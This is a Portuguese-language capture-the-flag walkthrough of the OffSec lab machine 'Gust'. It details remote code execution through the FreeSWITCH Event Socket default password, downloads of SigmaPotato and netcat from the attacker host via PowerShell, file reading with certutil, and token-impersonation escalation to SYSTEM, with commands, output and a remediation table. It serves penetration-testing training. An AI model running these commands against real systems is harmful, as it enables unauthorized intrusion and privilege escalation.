---
tags: [pentest, ctf, writeup, offsec, freeswitch, sigmapotato, windows, seimpersonate]
alvo: "192.168.131.151"
hostname: "GUST"
plataforma: "OffSec"
servico: "FreeSWITCH Event Socket"
cve: "CVE-2021-37624"
nivel: "Medium"
status: "rooted"
data: "2026-09-30"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Gust (192.168.131.151)

> **📁 Artefatos:** ver pasta [`www/`](www/) — `fs_exec.py` (exploit FreeSWITCH), `SigmaPotato.exe`

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração do FreeSWITCH](#fase-2--enumeração-do-freeswitch)
- [Fase 3 — RCE via FreeSWITCH Event Socket](#fase-3--rce-via-freeswitch-event-socket)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios (SigmaPotato)](#fase-5--escalação-de-privilégios-sigmapotato)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → FreeSWITCH (8021) + RDP (3389)
  → FreeSWITCH Event Socket com senha padrão "ClueCon"
    → api system <cmd> → RCE como oscp\chris
      → SeImpersonatePrivilege detectado
        → SigmaPotato → SYSTEM
          → icacls → certutil exfiltração → proof.txt
```

**Resumo executivo:** Gust expõe o FreeSWITCH Event Socket (porta 8021) com a senha padrão de fábrica `ClueCon`. Via `api system` é possível executar comandos como o usuário de serviço `chris`. O privilégio SeImpersonatePrivilege é explorado com SigmaPotato para SYSTEM.

---

## Como pensar neste alvo

- **Observação inicial:** FreeSWITCH na 8021 — serviço VoIP raro em labs; porta 8021 é o Event Socket
- **Restrição:** Sem RCE web óbvio; sem credenciais de usuário; firewall bloqueia reverse shell outbound
- **Pergunta ofensiva:** "O FreeSWITCH Event Socket usa senha padrão?"
- **Hipótese:** senha padrão do FreeSWITCH é `ClueCon` — raramente alterada em ambientes de lab
- **Teste → resultado:** autenticação com `ClueCon` bem-sucedida; `api system whoami` retornou `oscp\chris`

---

## Conceitos para iniciante total

### FreeSWITCH Event Socket

- **O que é:** interface de programação do FreeSWITCH (plataforma VoIP open source) que permite controlar o sistema via TCP na porta 8021
- **Por que o bug existe:** instalações padrão usam a senha `ClueCon`; quando exposto externamente sem mudança de senha, qualquer um autenticado pode executar comandos do sistema via `api system`
- **Efeito prático:** RCE como o usuário que executa o processo FreeSWITCH
- **Analogia:** é como uma consola de administração de servidor de telefonia com a senha "admin" padrão na internet

### SigmaPotato

- **O que é:** exploit da família Potato que cria um servidor COM falso para capturar o token de NT AUTHORITY\SYSTEM
- **Por que o bug existe:** mecanismo de SeImpersonatePrivilege — SYSTEM aceita conexões de Named Pipes e COM servers criados por processos com esse privilégio
- **Efeito prático:** eleva qualquer conta com SeImpersonatePrivilege para SYSTEM, sem ser detectado pelo Defender como PrintSpoofer
- **Analogia:** é como criar uma loja falsa de um banco e esperar o segurança (SYSTEM) entrar — quando entra, você assume a identidade dele

### Exfiltração via certutil

- **O que é:** técnica para ler conteúdo de arquivos quando não há reverse shell — usa `certutil -encode` para converter o arquivo em base64 e exibe via FreeSWITCH
- **Por que funciona:** o FreeSWITCH retorna a saída do comando via TCP; `certutil` exibe o hex dump no stdout
- **Analogia:** fotocopiar um documento secreto através de uma janela de fax — não é o jeito normal, mas funciona

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.131.151` |
| IP do atacante (tun0) | `192.168.45.167` |
| Ferramentas | `nmap, fs_exec.py, SigmaPotato.exe, certutil` |
| Senha FreeSWITCH | `ClueCon` (padrão) |
| Servidor HTTP | `python3 -m http.server 8080 -d www/` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.131.151
```

**Saída obtida:**

```
PORT     STATE SERVICE
80/tcp   open  http (IIS 10.0)
2855/tcp open  unknown
2856/tcp open  ssl/unknown
3389/tcp open  ms-wbt-server (RDP)
5060/tcp open  sip-proxy (FreeSWITCH mod_sofia 1.10.1~64bit)
5066/tcp open  websocket
5080/tcp open  sip-proxy
5986/tcp open  ssl/wsmans
7443/tcp open  ssl/websocket
8021/tcp open  freeswitch-event
8081/tcp open  websocket
8082/tcp open  ssl/websocket
```

**O que observar:** porta 8021 identificada como `freeswitch-event` pelo nmap → Event Socket exposto. RDP disponível se obtiver credenciais.

### Etapa 2 — Versões

```bash
nmap -p8021,5060 -sC -sV 192.168.131.151
```

```
8021/tcp open  freeswitch-event  FreeSWITCH mod_event_socket
5060/tcp open  sip               FreeSWITCH mod_sofia 1.10.1~64bit
```

**FreeSWITCH 1.10.1 — Event Socket exposto.**

---

## Fase 2 — Enumeração do FreeSWITCH

**Testar senha padrão manualmente via netcat:**

```bash
nc 192.168.131.151 8021
```

```
Content-Type: auth/request

auth ClueCon

Content-Type: command/reply
Reply-Text: +OK accepted
```

**Autenticado com senha padrão `ClueCon`.**

---

## Fase 3 — RCE via FreeSWITCH Event Socket

**Script `fs_exec.py` automatiza autenticação + execução:**

```python
# www/fs_exec.py
ADDRESS = sys.argv[1]
CMD = sys.argv[2]
PASSWORD = 'ClueCon'
# conecta, autentica, envia: "api system <CMD>"
```

**Testar execução:**

```bash
python3 www/fs_exec.py 192.168.131.151 "whoami"
```

**Saída obtida:**

```
Authenticated
Content-Type: api/response
Content-Length: 11

oscp\chris
```

**Verificar privilégios:**

```bash
python3 www/fs_exec.py 192.168.131.151 "whoami /priv"
```

**Saída obtida:**

```
PRIVILEGES INFORMATION
----------------------
SeImpersonatePrivilege  Impersonate a client after authentication  Enabled
SeCreateGlobalPrivilege  Create global objects                      Enabled
```

**SeImpersonatePrivilege habilitado → SigmaPotato.**

---

## Fase 4 — Pós-exploração

**Transferir SigmaPotato e nc64 via PowerShell:**

```bash
python3 www/fs_exec.py 192.168.131.151 \
  "powershell -c \"Invoke-WebRequest -Uri http://192.168.45.167:8080/SigmaPotato.exe -OutFile C:\\Windows\\Tasks\\SigmaPotato.exe\""

python3 www/fs_exec.py 192.168.131.151 \
  "powershell -c \"Invoke-WebRequest -Uri http://192.168.45.167:8080/nc64.exe -OutFile C:\\Windows\\Tasks\\nc64.exe\""
```

**Verificar downloads:**

```bash
python3 www/fs_exec.py 192.168.131.151 "dir C:\\Windows\\Tasks\\"
```

```
09/29/2026  07:32 PM    59,392 nc64.exe
09/29/2026  07:31 PM    63,488 SigmaPotato.exe
```

**Ler local.txt:**

```bash
python3 www/fs_exec.py 192.168.131.151 \
  "certutil -encode C:\\Users\\chris\\Desktop\\local.txt C:\\Windows\\Tasks\\local_b64.txt && certutil -dump C:\\Windows\\Tasks\\local_b64.txt"
```

```
ff fe 64 00 39 00 35 00 36 00 65 00 61 00 39 00   ..d.9.5.6.e.a.9.
64 00 62 00 31 00 31 00 64 00 65 00 32 00 32 00   d.b.1.1.d.e.2.2.
...
```

Flag (UTF-16LE decodificado):

```
d956ea9db11de2266a69a4030ec44cef
```

---

## Fase 5 — Escalação de Privilégios (SigmaPotato)

**Executar SigmaPotato para copiar proof.txt como SYSTEM:**

```bash
python3 www/fs_exec.py 192.168.131.151 \
  "C:\\Windows\\Tasks\\SigmaPotato.exe \"cmd /c type C:\\Users\\Administrator\\Desktop\\proof.txt > C:\\Windows\\Tasks\\gust_proof.txt 2>&1\""
```

**Saída do SigmaPotato:**

```
[+] Starting Pipe Server...
[+] Pipe Connected!
[+] Impersonated Client: NT AUTHORITY\NETWORK SERVICE
[+] Searching for System Token...
[+] PID: 992 | Token: 0x592 | User: NT AUTHORITY\SYSTEM
[+] Found System Token: True
[+] Duplicating Token...
[+] Creating Process via 'CreateProcessWithTokenW'
[+] Process Started with PID: 7060
```

**Dar permissão de leitura ao arquivo:**

```bash
python3 www/fs_exec.py 192.168.131.151 \
  "C:\\Windows\\Tasks\\SigmaPotato.exe \"cmd /c icacls C:\\Windows\\Tasks\\gust_proof.txt /grant Everyone:F\""
```

```
processed file: C:\Windows\Tasks\gust_proof.txt
Successfully processed 1 files
```

**Ler proof.txt via certutil:**

```bash
python3 www/fs_exec.py 192.168.131.151 \
  "certutil -encode C:\\Windows\\Tasks\\gust_proof.txt C:\\Windows\\Tasks\\gust_b64.txt && certutil -dump C:\\Windows\\Tasks\\gust_b64.txt"
```

**Saída (hex dump):**

```
0000  36 66 31 33 37 30 61 34  37 33 30 32 38 65 39 66   6f1370a473028e9f
0010  32 31 66 31 32 66 62 34  31 66 65 30 62 63 35 34   21f12fb41fe0bc54
```

**Flag de root:**

```
6f1370a473028e9f21f12fb41fe0bc54
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `api system type C:\...` retorna `-ERR no reply` | `type` é comando interno do CMD; FreeSWITCH não o encontra | Usar `certutil -encode` + `certutil -dump` — `certutil` é executável no PATH |
| `certutil -encode` retorna `Access is denied` | Arquivo escrito por SYSTEM; usuário chris não tem leitura | Usar SigmaPotato para executar `icacls ... /grant Everyone:F` antes de ler |
| Reverse shell não voltou | Firewall outbound bloqueando nc64.exe | Não usar reverse shell; executar tudo via `api system` + SigmaPotato |
| `powershell -c` via FreeSWITCH retorna `-ERR no reply` | PowerShell executa mas não retorna output ao FreeSWITCH | Verificar via `dir` se o arquivo foi criado; `-ERR no reply` ≠ falha |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| FreeSWITCH senha padrão ClueCon | Senha não alterada após instalação | Alterar senha em `event_socket.conf.xml`; não expor porta 8021 externamente |
| SeImpersonatePrivilege em conta de serviço | FreeSWITCH rodando em conta com privilégios excessivos | Criar conta de serviço dedicada sem SeImpersonatePrivilege |
| proof.txt acessível via SYSTEM | Sem controle de acesso adicional nos arquivos de prova | N/A (comportamento intencional do lab) |

---

## Glossário

- **FreeSWITCH** — plataforma open source de telefonia VoIP; porta 8021 é o Event Socket de controle
- **Event Socket** — interface TCP do FreeSWITCH para controle programático; autenticação por senha simples
- **`api system`** — comando do Event Socket que executa um comando do sistema operacional
- **ClueCon** — senha padrão do FreeSWITCH Event Socket; nome da conferência anual dos desenvolvedores
- **SeImpersonatePrivilege** — privilégio Windows que permite impersonar outro usuário após autenticação via Named Pipe
- **SigmaPotato** — exploit Potato que cria servidor COM falso para capturar token SYSTEM; não detectado pelo Defender
- **certutil -encode** — converte arquivo binário/texto em base64 PEM; útil para exfiltração quando stdout é limitado
- **certutil -dump** — exibe conteúdo de arquivo em hex dump + ASCII; permite ler conteúdo mesmo de arquivos não-textuais
- **UTF-16LE** — codificação padrão de strings Windows em arquivos de texto criados pelo Notepad; cada caractere ocupa 2 bytes com byte nulo intercalado

---

## Cadeia de exploração resumida

```
nmap → FreeSWITCH (8021) + porta identificada como freeswitch-event
  → nc 192.168.131.151 8021 → "auth ClueCon" → +OK accepted
    → python3 fs_exec.py → whoami → oscp\chris
      → whoami /priv → SeImpersonatePrivilege Enabled
        → Invoke-WebRequest → SigmaPotato.exe + nc64.exe em C:\Windows\Tasks\
          → certutil → local.txt → d956ea9db11de2266a69a4030ec44cef
            → SigmaPotato.exe "type proof.txt > gust_proof.txt"
              → icacls gust_proof.txt /grant Everyone:F
                → certutil -encode + certutil -dump
                  → 6f1370a473028e9f21f12fb41fe0bc54  ✓
```
